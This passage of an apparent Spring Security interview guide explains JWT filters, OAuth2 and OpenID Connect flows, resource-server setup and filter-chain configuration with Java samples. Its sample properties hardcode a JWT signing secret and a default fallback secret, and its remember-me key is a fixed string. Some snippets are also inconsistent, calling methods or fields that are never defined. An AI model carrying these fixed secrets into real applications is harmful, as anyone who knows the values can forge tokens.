| **X-Content-Type-Options** | Prevent MIME sniffing | MIME type confusion attacks | Very Simple |
| **Content-Security-Policy** | Control all resource loading | XSS, injection, clickjacking, etc. | Complex but powerful |

**Best Practice:**
```java
// Use all three together for maximum security
http
    .headers(headers -> headers
        .frameOptions(frame -> frame.deny())
        .contentTypeOptions(Customizer.withDefaults())
        .contentSecurityPolicy(csp -> csp
            .policyDirectives(buildStrictCspPolicy())
        )
    );
```

---

Let me continue with the JWT & OAuth2 section and remaining questions...

## JWT & Token-Based Authentication

### 25. How do stateless authentication mechanisms (like JWT) work with Spring Security?

JWT (JSON Web Token) enables stateless authentication where all user information is contained in the token itself.

```mermaid
sequenceDiagram
    participant Client
    participant Server
    participant JWTFilter as JWT Filter
    participant AuthManager as Auth Manager
    participant Resource
    
    Note over Client,Resource: Login Phase
    Client->>Server: POST /login<br/>{username, password}
    Server->>AuthManager: Authenticate
    AuthManager-->>Server: Authentication Success
    Server->>Server: Generate JWT Token
    Server-->>Client: {token: "eyJhbG..."}
    
    Note over Client,Resource: Subsequent Requests
    Client->>JWTFilter: GET /api/data<br/>Authorization: Bearer eyJhbG...
    JWTFilter->>JWTFilter: Extract & Validate Token
    JWTFilter->>JWTFilter: Parse Claims<br/>(username, roles, exp)
    JWTFilter->>JWTFilter: Create Authentication<br/>Set SecurityContext
    JWTFilter->>Resource: Forward Request
    Resource-->>Client: Response
    
    Note over JWTFilter: SecurityContext cleared after request
```

**JWT Structure:**

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMTIzIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

[Header].[Payload].[Signature]

Header (Base64):
{
  "alg": "HS256",
  "typ": "JWT"
}

Payload (Base64):
{
  "sub": "user123",
  "name": "John Doe",
  "roles": ["ROLE_USER"],
  "iat": 1516239022,
  "exp": 1516242622
}

Signature:
HMACSHA256(
  base64UrlEncode(header) + "." + base64UrlEncode(payload),
  secret_key
)
```

**Complete JWT Implementation:**

```java
// 1. JWT Service
@Service
public class JwtService {
    
    @Value("${jwt.secret}")
    private String secretKey;
    
    @Value("${jwt.expiration}")
    private Long jwtExpiration;  // milliseconds
    
    private Key getSigningKey() {
        byte[] keyBytes = Decoders.BASE64.decode(secretKey);
        return Keys.hmacShaKeyFor(keyBytes);
    }
    
    // Generate token
    public String generateToken(Authentication authentication) {
        UserDetails userDetails = (UserDetails) authentication.getPrincipal();
        
        Map<String, Object> claims = new HashMap<>();
        claims.put("roles", userDetails.getAuthorities().stream()
            .map(GrantedAuthority::getAuthority)
            .collect(Collectors.toList()));
        
        return Jwts.builder()
            .setClaims(claims)
            .setSubject(userDetails.getUsername())
            .setIssuedAt(new Date())
            .setExpiration(new Date(System.currentTimeMillis() + jwtExpiration))
            .signWith(getSigningKey(), SignatureAlgorithm.HS256)
            .compact();
    }
    
    // Extract username
    public String extractUsername(String token) {
        return extractClaim(token, Claims::getSubject);
    }
    
    // Extract expiration
    public Date extractExpiration(String token) {
        return extractClaim(token, Claims::getExpiration);
    }
    
    // Extract any claim
    public <T> T extractClaim(String token, Function<Claims, T> claimsResolver) {
        final Claims claims = extractAllClaims(token);
        return claimsResolver.apply(claims);
    }
    
    private Claims extractAllClaims(String token) {
        return Jwts.parserBuilder()
            .setSigningKey(getSigningKey())
            .build()
            .parseClaimsJws(token)
            .getBody();
    }
    
    // Check if token is expired
    private Boolean isTokenExpired(String token) {
        return extractExpiration(token).before(new Date());
    }
    
    // Validate token
    public Boolean validateToken(String token, UserDetails userDetails) {
        final String username = extractUsername(token);
        return (username.equals(userDetails.getUsername()) && !isTokenExpired(token));
    }
    
    // Extract roles
    public List<String> extractRoles(String token) {
        Claims claims = extractAllClaims(token);
        return claims.get("roles", List.class);
    }
}

// 2. JWT Authentication Filter
@Component
public class JwtAuthenticationFilter extends OncePerRequestFilter {
    
    @Autowired
    private JwtService jwtService;
    
    @Autowired
    private UserDetailsService userDetailsService;
    
    @Override
    protected void doFilterInternal(
            HttpServletRequest request,
            HttpServletResponse response,
            FilterChain filterChain) throws ServletException, IOException {
        
        // Extract JWT from Authorization header
        final String authHeader = request.getHeader("Authorization");
        
        if (authHeader == null || !authHeader.startsWith("Bearer ")) {
            filterChain.doFilter(request, response);
            return;
        }
        
        try {
            // Extract token
            final String jwt = authHeader.substring(7);
            final String username = jwtService.extractUsername(jwt);
            
            // If username is valid and no authentication in context
            if (username != null && 
                SecurityContextHolder.getContext().getAuthentication() == null) {
                
                // Load user details
                UserDetails userDetails = userDetailsService.loadUserByUsername(username);
                
                // Validate token
                if (jwtService.validateToken(jwt, userDetails)) {
                    // Create authentication token
                    UsernamePasswordAuthenticationToken authToken = 
                        new UsernamePasswordAuthenticationToken(
                            userDetails,
                            null,
                            userDetails.getAuthorities()
                        );
                    
                    // Set details
                    authToken.setDetails(
                        new WebAuthenticationDetailsSource().buildDetails(request)
                    );
                    
                    // Set authentication in SecurityContext
                    SecurityContextHolder.getContext().setAuthentication(authToken);
                }
            }
        } catch (Exception e) {
            logger.error("Cannot set user authentication: {}", e);
        }
        
        filterChain.doFilter(request, response);
    }
}

// 3. Security Configuration
@Configuration
@EnableWebSecurity
@EnableMethodSecurity
public class SecurityConfig {
    
    @Autowired
    private JwtAuthenticationFilter jwtAuthFilter;
    
    @Autowired
    private AuthenticationProvider authenticationProvider;
    
    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -> csrf.disable())
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/auth/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            )
            .authenticationProvider(authenticationProvider)
            .addFilterBefore(jwtAuthFilter, 
                UsernamePasswordAuthenticationFilter.class);
        
        return http.build();
    }
    
    @Bean
    public AuthenticationProvider authenticationProvider(
            UserDetailsService userDetailsService,
            PasswordEncoder passwordEncoder) {
        DaoAuthenticationProvider authProvider = new DaoAuthenticationProvider();
        authProvider.setUserDetailsService(userDetailsService);
        authProvider.setPasswordEncoder(passwordEncoder);
        return authProvider;
    }
    
    @Bean
    public AuthenticationManager authenticationManager(
            AuthenticationConfiguration config) throws Exception {
        return config.getAuthenticationManager();
    }
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }
}

// 4. Authentication Controller
@RestController
@RequestMapping("/api/auth")
public class AuthenticationController {
    
    @Autowired
    private AuthenticationManager authenticationManager;
    
    @Autowired
    private JwtService jwtService;
    
    @Autowired
    private UserService userService;
    
    @PostMapping("/login")
    public ResponseEntity<AuthResponse> login(@RequestBody LoginRequest request) {
        // Authenticate user
        Authentication authentication = authenticationManager.authenticate(
            new UsernamePasswordAuthenticationToken(
                request.getUsername(),
                request.getPassword()
            )
        );
        
        // Generate JWT
        String token = jwtService.generateToken(authentication);
        
        return ResponseEntity.ok(new AuthResponse(token));
    }
    
    @PostMapping("/register")
    public ResponseEntity<AuthResponse> register(@RequestBody RegisterRequest request) {
        // Register user
        User user = userService.register(request);
        
        // Create authentication
        Authentication authentication = new UsernamePasswordAuthenticationToken(
            user.getUsername(),
            user.getPassword(),
            user.getAuthorities()
        );
        
        // Generate JWT
        String token = jwtService.generateToken(authentication);
        
        return ResponseEntity.ok(new AuthResponse(token));
    }
    
    @PostMapping("/refresh")
    public ResponseEntity<AuthResponse> refresh(
            @RequestHeader("Authorization") String authHeader) {
        
        String token = authHeader.substring(7);
        String username = jwtService.extractUsername(token);
        
        UserDetails userDetails = userDetailsService.loadUserByUsername(username);
        
        if (jwtService.validateToken(token, userDetails)) {
            Authentication auth = new UsernamePasswordAuthenticationToken(
                userDetails, null, userDetails.getAuthorities());
            
            String newToken = jwtService.generateToken(auth);
            return ResponseEntity.ok(new AuthResponse(newToken));
        }
        
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
    }
}

// 5. DTOs
@Data
public class LoginRequest {
    private String username;
    private String password;
}

@Data
@AllArgsConstructor
public class AuthResponse {
    private String token;
    private String tokenType = "Bearer";
    
    public AuthResponse(String token) {
        this.token = token;
    }
}

// 6. Protected Resource
@RestController
@RequestMapping("/api/users")
public class UserController {
    
    @GetMapping("/profile")
    public ResponseEntity<UserProfile> getProfile() {
        // Get current user from SecurityContext
        Authentication authentication = 
            SecurityContextHolder.getContext().getAuthentication();
        String username = authentication.getName();
        
        UserProfile profile = userService.getProfile(username);
        return ResponseEntity.ok(profile);
    }
    
    @PutMapping("/profile")
    @PreAuthorize("hasRole('USER')")
    public ResponseEntity<UserProfile> updateProfile(
            @RequestBody UpdateProfileRequest request) {
        
        Authentication authentication = 
            SecurityContextHolder.getContext().getAuthentication();
        String username = authentication.getName();
        
        UserProfile updated = userService.updateProfile(username, request);
        return ResponseEntity.ok(updated);
    }
    
    @DeleteMapping("/{id}")
    @PreAuthorize("hasRole('ADMIN')")
    public ResponseEntity<Void> deleteUser(@PathVariable Long id) {
        userService.deleteUser(id);
        return ResponseEntity.noContent().build();
    }
}
```

**Client-Side Usage:**

```javascript
// Login
async function login(username, password) {
    const response = await fetch('/api/auth/login', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({ username, password })
    });
    
    const data = await response.json();
    
    // Store token
    localStorage.setItem('token', data.token);
    
    return data.token;
}

// Make authenticated request
async function getProfile() {
    const token = localStorage.getItem('token');
    
    const response = await fetch('/api/users/profile', {
        method: 'GET',
        headers: {
            'Authorization': `Bearer ${token}`
        }
    });
    
    return await response.json();
}

// Axios configuration
import axios from 'axios';

// Set token in all requests
const token = localStorage.getItem('token');
if (token) {
    axios.defaults.headers.common['Authorization'] = `Bearer ${token}`;
}

// Interceptor for expired tokens
axios.interceptors.response.use(
    response => response,
    async error => {
        if (error.response.status === 401) {
            // Token expired, redirect to login
            localStorage.removeItem('token');
            window.location.href = '/login';
        }
        return Promise.reject(error);
    }
);
```

**application.properties:**

```properties
# JWT Configuration
jwt.secret=404E635266556A586E3272357538782F413F4428472B4B6250645367566B5970
jwt.expiration=86400000
# 24 hours in milliseconds

# Or use environment variable
jwt.secret=${JWT_SECRET:default_secret_key_change_in_production}
jwt.expiration=${JWT_EXPIRATION:86400000}
```

**Refresh Token Pattern:**

```java
@Service
public class RefreshTokenService {
    
    @Autowired
    private RefreshTokenRepository repository;
    
    public RefreshToken createRefreshToken(String username) {
        RefreshToken refreshToken = RefreshToken.builder()
            .user(userRepository.findByUsername(username))
            .token(UUID.randomUUID().toString())
            .expiryDate(Instant.now().plusMillis(604800000))  // 7 days
            .build();
        
        return repository.save(refreshToken);
    }
    
    public RefreshToken verifyExpiration(RefreshToken token) {
        if (token.getExpiryDate().compareTo(Instant.now()) < 0) {
            repository.delete(token);
            throw new TokenRefreshException("Refresh token expired");
        }
        return token;
    }
}

@PostMapping("/refresh")
public ResponseEntity<?> refreshToken(@RequestBody TokenRefreshRequest request) {
    String refreshToken = request.getRefreshToken();
    
    return refreshTokenService.findByToken(refreshToken)
        .map(refreshTokenService::verifyExpiration)
        .map(RefreshToken::getUser)
        .map(user -> {
            String token = jwtService.generateTokenFromUsername(user.getUsername());
            return ResponseEntity.ok(new TokenRefreshResponse(token, refreshToken));
        })
        .orElseThrow(() -> new TokenRefreshException("Refresh token not found"));
}
```

---

### 26. Where should you validate JWT tokens in the Spring Security filter chain?

JWT validation should occur **early in the filter chain**, specifically **before** UsernamePasswordAuthenticationFilter.

**Correct Position:**
```java
http
    .addFilterBefore(
        jwtAuthFilter,
        UsernamePasswordAuthenticationFilter.class  // ← Before this
    );
```

**Why this position?**
1. Early validation before other authentication mechanisms
2. Establishes SecurityContext for subsequent filters
3. Standard position for custom authentication filters

**Complete Implementation:**
```java
@Component
public class JwtAuthenticationFilter extends OncePerRequestFilter {
    
    @Autowired
    private JwtService jwtService;
    
    @Autowired
    private UserDetailsService userDetailsService;
    
    @Override
    protected void doFilterInternal(
            HttpServletRequest request,
            HttpServletResponse response,
            FilterChain filterChain) throws ServletException, IOException {
        
        try {
            String jwt = extractJwtFromRequest(request);
            
            if (jwt != null && jwtService.validateToken(jwt)) {
                String username = jwtService.extractUsername(jwt);
                UserDetails userDetails = userDetailsService.loadUserByUsername(username);
                
                UsernamePasswordAuthenticationToken authentication =
                    new UsernamePasswordAuthenticationToken(
                        userDetails, null, userDetails.getAuthorities());
                
                SecurityContextHolder.getContext().setAuthentication(authentication);
            }
        } catch (Exception ex) {
            logger.error("Could not set user authentication", ex);
        }
        
        filterChain.doFilter(request, response);
    }
    
    private String extractJwtFromRequest(HttpServletRequest request) {
        String bearerToken = request.getHeader("Authorization");
        if (StringUtils.hasText(bearerToken) && bearerToken.startsWith("Bearer ")) {
            return bearerToken.substring(7);
        }
        return null;
    }
}
```

---

### 27-28. JWT Advantages, Disadvantages, and Custom Filters

**JWT Advantages:**
- Stateless (no server-side session storage)
- Horizontally scalable (any server can validate)
- Mobile-friendly (easy token management)
- Microservices-friendly (each service validates independently)

**JWT Disadvantages:**
- Difficult to revoke before expiration
- Larger payload than session cookies
- XSS vulnerability if stored in localStorage
- Cannot update claims until token expires

**Best Practice - Hybrid Approach:**
```java
// Short-lived access tokens (15 min)
// Long-lived refresh tokens (7 days) stored in DB
@PostMapping("/login")
public AuthResponse login(@RequestBody LoginRequest request) {
    Authentication auth = authenticate(request);
    
    String accessToken = jwtService.generateAccessToken(auth);  // 15 min
    String refreshToken = refreshTokenService.createRefreshToken(auth.getName());  // 7 days, in DB
    
    return new AuthResponse(accessToken, refreshToken);
}
```

---

## OAuth2 & OpenID Connect

### 29. What is OAuth2 and how does it differ from traditional authentication?

**OAuth2 = Authorization Framework**, not an authentication protocol.

**Traditional Authentication:**
```
User → Provides credentials → Application validates → Access granted
```

**OAuth2:**
```
User → Authorizes application → Gets token → Application uses token to access resources
```

**Key Concepts:**
- **Resource Owner**: User
- **Client**: Your application
- **Authorization Server**: Issues tokens (e.g., Google, GitHub)
- **Resource Server**: API with protected resources

**OAuth2 Flow:**
```mermaid
sequenceDiagram
    participant User
    participant Client as Client App
    participant AuthServer as Auth Server
    participant Resource as Resource Server
    
    User->>Client: Click "Login with Google"
    Client->>AuthServer: Redirect to authorization endpoint
    AuthServer->>User: Show consent screen
    User->>AuthServer: Approve
    AuthServer->>Client: Redirect with authorization code
    Client->>AuthServer: Exchange code for tokens
    AuthServer->>Client: Access token + Refresh token
    Client->>Resource: API request with access token
    Resource->>Client: Protected data
```

**Spring Security OAuth2 Configuration:**
```java
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope:
              - email
              - profile
        provider:
          google:
            authorization-uri: https://accounts.google.com/o/oauth2/v2/auth
            token-uri: https://oauth2.googleapis.com/token
            user-info-uri: https://www.googleapis.com/oauth2/v3/userinfo
```

```java
@Configuration
@EnableWebSecurity
public class OAuth2SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/login")
                .defaultSuccessUrl("/dashboard")
                .userInfoEndpoint(userInfo -> userInfo
                    .userService(customOAuth2UserService)
                )
            )
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/login", "/error").permitAll()
                .anyRequest().authenticated()
            );
        
        return http.build();
    }
}
```

---

### 30. Explain the different OAuth2 grant types

**1. Authorization Code (Most Secure)**
- For web applications with backend
- Most common and secure
```
User → Auth Server → Auth Code → Backend exchanges code for token
```

**2. PKCE (Proof Key for Code Exchange)**
- For mobile/SPA applications
- Authorization Code + additional security
```
Client generates code_verifier → Auth with code_challenge → Exchange with code_verifier
```

**3. Client Credentials**
- Machine-to-machine
- No user involvement
```java
@Configuration
public class OAuth2ClientConfig {
    
    @Bean
    public OAuth2AuthorizedClientManager authorizedClientManager(
            ClientRegistrationRepository clientRegistrationRepository,
            OAuth2AuthorizedClientRepository authorizedClientRepository) {
        
        OAuth2AuthorizedClientProvider authorizedClientProvider =
            OAuth2AuthorizedClientProviderBuilder.builder()
                .clientCredentials()
                .build();
        
        DefaultOAuth2AuthorizedClientManager authorizedClientManager =
            new DefaultOAuth2AuthorizedClientManager(
                clientRegistrationRepository,
                authorizedClientRepository);
        
        authorizedClientManager.setAuthorizedClientProvider(authorizedClientProvider);
        
        return authorizedClientManager;
    }
}
```

**4. Refresh Token**
- Get new access token using refresh token
- Extends session without re-authentication

**5. Implicit (Deprecated)**
- Returns token directly in URL
- Not recommended due to security issues

**6. Password (Deprecated)**
- Client collects user credentials
- Only for highly trusted clients

---

### 31. What is the difference between OAuth2 and OpenID Connect?

**OAuth2**: Authorization framework (What can you access?)
**OpenID Connect**: Authentication layer on top of OAuth2 (Who are you?)

```mermaid
graph TD
    A[OpenID Connect OIDC] -->|Built on top of| B[OAuth2]
    
    B --> C[Authorization]
    B --> D[Access Token]
    B --> E[What can you do?]
    
    A --> F[Authentication]
    A --> G[ID Token JWT]
    A --> H[Who are you?]
    
    style A fill:#4caf50
    style B fill:#2196f3
```

**OAuth2 Response:**
```json
{
  "access_token": "ya29.a0AfH6SMBx...",
  "token_type": "Bearer",
  "expires_in": 3600,
  "scope": "https://www.googleapis.com/auth/drive.readonly"
}
```

**OpenID Connect Response (adds ID Token):**
```json
{
  "access_token": "ya29.a0AfH6SMBx...",
  "id_token": "eyJhbGciOiJSUzI1NiIs...",
  "token_type": "Bearer",
  "expires_in": 3600
}
```

**ID Token (JWT) contains:**
```json
{
  "iss": "https://accounts.google.com",
  "sub": "110169484474386276334",
  "email": "user@example.com",
  "email_verified": true,
  "name": "John Doe",
  "picture": "https://lh3.googleusercontent.com/...",
  "given_name": "John",
  "family_name": "Doe",
  "iat": 1516239022,
  "exp": 1516242622
}
```

**Spring Security Configuration:**
```java
@Configuration
public class OIDCConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .oauth2Login(oauth2 -> oauth2
                .userInfoEndpoint(userInfo -> userInfo
                    .oidcUserService(oidcUserService())
                )
            );
        
        return http.build();
    }
    
    @Bean
    public OidcUserService oidcUserService() {
        OidcUserService delegate = new OidcUserService();
        
        return new OidcUserService() {
            @Override
            public OidcUser loadUser(OidcUserRequest userRequest) {
                OidcUser oidcUser = delegate.loadUser(userRequest);
                
                // Custom processing of ID Token claims
                Map<String, Object> claims = oidcUser.getClaims();
                String email = (String) claims.get("email");
                
                // Save user to database or perform other actions
                userService.processOidcUser(oidcUser);
                
                return oidcUser;
            }
        };
    }
}
```

---

### 32. How does Spring Security support OAuth2 Resource Servers?

**Resource Server** = API that validates OAuth2 access tokens and serves protected resources.

**Configuration:**
```java
@Configuration
@EnableWebSecurity
public class ResourceServerConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .requestMatchers("/api/**").authenticated()
            )
            .oauth2ResourceServer(oauth2 -> oauth2
                .jwt(jwt -> jwt
                    .jwtAuthenticationConverter(jwtAuthenticationConverter())
                )
            );
        
        return http.build();
    }
    
    @Bean
    public JwtAuthenticationConverter jwtAuthenticationConverter() {
        JwtGrantedAuthoritiesConverter grantedAuthoritiesConverter = 
            new JwtGrantedAuthoritiesConverter();
        grantedAuthoritiesConverter.setAuthorityPrefix("ROLE_");
        grantedAuthoritiesConverter.setAuthoritiesClaimName("roles");
        
        JwtAuthenticationConverter jwtAuthenticationConverter = 
            new JwtAuthenticationConverter();
        jwtAuthenticationConverter.setJwtGrantedAuthoritiesConverter(
            grantedAuthoritiesConverter);
        
        return jwtAuthenticationConverter;
    }
}
```

**application.yml:**
```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: https://auth-server.com
          # OR
          jwk-set-uri: https://auth-server.com/.well-known/jwks.json
```

**Protected Resource:**
```java
@RestController
@RequestMapping("/api")
public class ResourceController {
    
    @GetMapping("/user")
    public UserInfo getUserInfo(@AuthenticationPrincipal Jwt jwt) {
        String userId = jwt.getSubject();
        String email = jwt.getClaim("email");
        List<String> scopes = jwt.getClaim("scope");
        
        return new UserInfo(userId, email, scopes);
    }
    
    @GetMapping("/admin")
    @PreAuthorize("hasRole('ADMIN')")
    public String admin() {
        return "Admin content";
    }
}
```

---

## Configuration

### 33. What's the difference between WebSecurityConfigurerAdapter and the new SecurityFilterChain approach?

**Old Way (Deprecated):**
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig extends WebSecurityConfigurerAdapter {
    
    @Override
    protected void configure(HttpSecurity http) throws Exception {
        http
            .authorizeRequests()
                .antMatchers("/public/**").permitAll()
                .anyRequest().authenticated()
            .and()
            .formLogin();
    }
    
    @Override
    protected void configure(AuthenticationManagerBuilder auth) throws Exception {
        auth.userDetailsService(userDetailsService)
            .passwordEncoder(passwordEncoder());
    }
}
```

**New Way (Spring Security 5.7+):**
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(Customizer.withDefaults());
        
        return http.build();
    }
    
    @Bean
    public AuthenticationManager authenticationManager(
            UserDetailsService userDetailsService,
            PasswordEncoder passwordEncoder) {
        
        DaoAuthenticationProvider authProvider = new DaoAuthenticationProvider();
        authProvider.setUserDetailsService(userDetailsService);
        authProvider.setPasswordEncoder(passwordEncoder);
        
        return new ProviderManager(authProvider);
    }
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }
}
```

**Benefits of New Approach:**
- Component-based (better for testing)
- Multiple SecurityFilterChains possible
- Clearer dependency injection
- Lambda DSL for better readability

---

### 34. How do you configure multiple security filter chains?

**Use @Order to define precedence:**

```java
@Configuration
@EnableWebSecurity
public class MultipleSecurityConfig {
    
    // API endpoints (stateless)
    @Bean
    @Order(1)
    public SecurityFilterChain apiFilterChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/api/**")
            .csrf(csrf -> csrf.disable())
            .sessionManagement(session -> 
                session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(Customizer.withDefaults()));
        
        return http.build();
    }
    
    // Admin panel (form login)
    @Bean
    @Order(2)
    public SecurityFilterChain adminFilterChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/admin/**")
            .authorizeHttpRequests(auth -> auth
                .anyRequest().hasRole("ADMIN")
            )
            .formLogin(form -> form
                .loginPage("/admin/login")
                .defaultSuccessUrl("/admin/dashboard")
            );
        
        return http.build();
    }
    
    // Web application (default)
    @Bean
    @Order(3)
    public SecurityFilterChain webFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/home", "/about").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(Customizer.withDefaults());
        
        return http.build();
    }
}
```

---

### 35. What is the purpose of @EnableWebSecurity and @EnableGlobalMethodSecurity?

**@EnableWebSecurity:**
- Enables Spring Security's web security support
- Provides WebSecurityConfigurer integration
- Required for Spring Security configuration

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    // Security configuration
}
```

**@EnableGlobalMethodSecurity (deprecated) / @EnableMethodSecurity (new):**
- Enables method-level security
- Allows @PreAuthorize, @PostAuthorize, @Secured annotations

```java
// Old
@Configuration
@EnableGlobalMethodSecurity(
    prePostEnabled = true,
    securedEnabled = true,
    jsr250Enabled = true
)
public class MethodSecurityConfig {
}

// New
@Configuration
@EnableMethodSecurity(
    prePostEnabled = true,
    securedEnabled = true,
    jsr250Enabled = true
)
public class MethodSecurityConfig {
}
```

---

### 36. Explain the difference between .permitAll() and .anonymous()

**permitAll()**: Allows anyone (authenticated or not)
**anonymous()**: Only unauthenticated users

```java
http
    .authorizeHttpRequests(auth -> auth
        .requestMatchers("/public/**").permitAll()  // Everyone
        .requestMatchers("/login", "/register").anonymous()  // Only unauthenticated
        .requestMatchers("/profile/**").authenticated()  // Only authenticated
    );
```

**Example:**
```
/public/info → permitAll()
  - Anonymous user: ✅ Access granted
  - Authenticated user: ✅ Access granted

/login → anonymous()
  - Anonymous user: ✅ Access granted
  - Authenticated user: ❌ Access denied (redirect to home)

/profile → authenticated()
  - Anonymous user: ❌ Access denied (redirect to login)
  - Authenticated user: ✅ Access granted
```

---

## Best Practices & Advanced

### 37. What is the principle of least privilege?

**Principle**: Grant minimum necessary permissions.

**Bad:**
```java
@PreAuthorize("hasRole('USER')")
public void deleteAllUsers() {  // ❌ Too permissive
    userRepository.deleteAll();
}
```

**Good:**
```java
@PreAuthorize("hasRole('ADMIN')")
public void deleteUser(Long userId) {  // ✅ Specific permission
    userRepository.deleteById(userId);
}

@PreAuthorize("hasRole('USER') and #userId == authentication.principal.id")
public void updateOwnProfile(Long userId, ProfileDTO profile) {  // ✅ Own data only
    userService.updateProfile(userId, profile);
}
```

---

### 38-42. Additional Best Practices

**38. Remember Me:**
```java
http
    .rememberMe(remember -> remember
        .key("uniqueAndSecret")
        .tokenValiditySeconds(86400)  // 24 hours
        .userDetailsService(userDetailsService)
    );
```

**39. HTTP Basic Auth (Use only over HTTPS):**
```java
http.httpBasic(Customizer.withDefaults());
```

**40. Handle Authentication Failures:**
```java
http
    .formLogin(form -> form
        .failureHandler((request, response, exception) -> {
            logger.warn("Login failed: {}", exception.getMessage());
            response.sendRedirect("/login?error=true");
        })
    )
    .exceptionHandling(ex -> ex
        .authenticationEntryPoint((request, response, authException) -> {
            response.sendError(HttpServletResponse.SC_UNAUTHORIZED);
        })
        .accessDeniedHandler((request, response, accessDeniedException) -> {
            response.sendError(HttpServletResponse.SC_FORBIDDEN);
        })
    );
```

**41. Password Encoding:**
```java
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);  // Strength 12
    // Or Argon2 (more secure)
    // return new Argon2PasswordEncoder();
}
```

**42. Custom Authentication Logic:**
```java
@Component
public class CustomAuthenticationProvider implements AuthenticationProvider {
    
    @Override
    public Authentication authenticate(Authentication authentication) {
        String username = authentication.getName();
        String password = authentication.getCredentials().toString();
        
        // Custom validation
        if (customValidation(username, password)) {
            return new UsernamePasswordAuthenticationToken(
                username, password, getAuthorities(username));
        }
        
        throw new BadCredentialsException("Authentication failed");
    }
    
    @Override
    public boolean supports(Class<?> authentication) {
        return UsernamePasswordAuthenticationToken.class
            .isAssignableFrom(authentication);
    }
}
```

---

## Summary & Quick Reference

**Core Concepts:**
1. **Filter Chain**: Request → Filters → Controller
2. **Authentication**: Who are you? (401)
3. **Authorization**: What can you do? (403)
4. **SecurityContext**: Thread-local authentication storage
5. **CSRF**: Protect against cross-site request forgery

**Common Configurations:**

```java
// REST API with JWT
@Bean
public SecurityFilterChain apiChain(HttpSecurity http) {
    return http
        .securityMatcher("/api/**")
        .csrf(csrf -> csrf.disable())
        .sessionManagement(s -> s.sessionCreationPolicy(STATELESS))
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .addFilterBefore(jwtFilter, UsernamePasswordAuthenticationFilter.class)
        .build();
}

// Web App with Form Login
@Bean
public SecurityFilterChain webChain(HttpSecurity http) {
    return http
        .authorizeHttpRequests(a -> a
            .requestMatchers("/public/**").permitAll()
            .anyRequest().authenticated())
        .formLogin(Customizer.withDefaults())
        .csrf(Customizer.withDefaults())
        .build();
}
```

**Key Annotations:**
- `@EnableWebSecurity` - Enable security
- `@EnableMethodSecurity` - Enable method-level security
- `@PreAuthorize("hasRole('ADMIN')")` - Before method execution
- `@PostAuthorize` - After method execution
- `@Secured("ROLE_ADMIN")` - Simple role check
- `@RolesAllowed("ADMIN")` - JSR-250 standard

**Security Headers:**
- `X-Content-Type-Options: nosniff`
- `X-Frame-Options: DENY`
- `Strict-Transport-Security`
- `Content-Security-Policy`
- `X-XSS-Protection`

**Testing:**
```java
@Test
@WithMockUser(roles = "ADMIN")
void testAdminEndpoint() throws Exception {
    mockMvc.perform(get("/admin/users"))
        .andExpect(status().isOk());
}

@Test
void testUnauthorized() throws Exception {
    mockMvc.perform(get("/admin/users"))
        .andExpect(status().isUnauthorized());
}
```

---

This comprehensive guide covers all Spring Security conceptual questions with detailed explanations, diagrams, and code examples. Use it as a reference for interviews, learning, or implementation!
